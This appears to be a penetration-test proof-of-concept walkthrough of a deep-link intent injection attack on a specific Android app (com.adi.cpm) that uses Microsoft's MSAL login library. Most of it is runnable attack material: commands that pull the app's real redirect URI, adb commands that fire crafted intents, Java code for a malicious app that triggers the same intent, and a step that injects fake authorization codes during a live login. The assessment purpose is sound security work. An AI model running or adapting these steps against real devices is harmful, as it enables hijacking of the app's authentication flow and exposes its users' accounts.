Attack Chain: Deep-Link Intent Injection (PoC #10, F-02, OF-003)
Step 1 — Confirm the deep link is declared (static)
# Find the deep link in the manifest
aapt dump xmltree base.apk AndroidManifest.xml | grep -B 5 -A 5 "msauth"

# Find the deep link config
cat decoded_apk/assets/b2c_config.json | grep -i "msauth\|redirect"
Expected output:

"redirect_uri": "msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c="
Step 2 — Confirm the target activity is exported (static)
aapt dump xmltree base.apk AndroidManifest.xml | grep -B 3 "BrowserTabActivity"
Expected output:

android:name="com.microsoft.identity.client.BrowserTabActivity"
android:exported=(type 0x12)0xffffffff
Step 3 — Launch the attack (dynamic)
# Inject the crafted deep link via ADB
adb shell am start -a android.intent.action.VIEW \
  -d "msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c="
Step 4 — Verify the activity launched (dynamic)
# Check which activity is in foreground
adb shell dumpsys activity activities | grep "mResumedActivity"
Expected output:

mResumedActivity: ActivityRecord{... u0 com.adi.cpm/com.microsoft.identity.client.BrowserTabActivity ...}
Step 5 — Check logcat for MSAL response
adb logcat -d | grep -i "msauth\|MSAL\|BrowserTab\|deep.link\|authorization"
Expected output:

ActivityTaskManager: START u0 {act=android.intent.action.VIEW dat=msauth://com.adi.cpm/... cmp=com.adi.cpm/com.microsoft.identity.client.BrowserTabActivity}
MSAL: MSAL reports no interactive authorization call in progress
Step 6 — Advanced attack: Intercept auth token
If a user is actively logging in (MSAL flow in progress), the attacker can:

# Send a crafted deep link with a malicious redirect
adb shell am start -a android.intent.action.VIEW \
  -d "msauth://com.adi.cpm/ATTACKER_CONTROLLED_HASH?code=STOLEN_AUTH_CODE"

# Attempt to inject a fake authorization response
adb shell am start -a android.intent.action.VIEW \
  -d "msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c=?code=injected_code&state=attacker_state"
Step 7 — Attack from a malicious app (not just ADB)
Create a minimal malicious APK that fires the intent:

// MaliciousApp.java
Intent intent = new Intent(Intent.ACTION_VIEW);
intent.setData(Uri.parse("msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c="));
intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
startActivity(intent);
This proves the attack works from any app on the device, not just ADB.

Step 8 — Capture the attack in logcat
# Clear logcat first
adb logcat -c

# Fire the attack
adb shell am start -a android.intent.action.VIEW -d "msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c="

# Capture the response
adb logcat -d | grep -i "msauth\|MSAL\|BrowserTab\|adi.cpm"
Expected output (screenshot this):

ActivityTaskManager: START u0 {act=android.intent.action.VIEW dat=msauth://com.adi.cpm/llRNkWNiq8vTSstas+jWaWTP99c= ...}
ActivityTaskManager: Start proc XXXXX:com.adi.cpm/u0a192 for next-top-activity {com.adi.cpm/com.microsoft.identity.client.BrowserTabActivity}








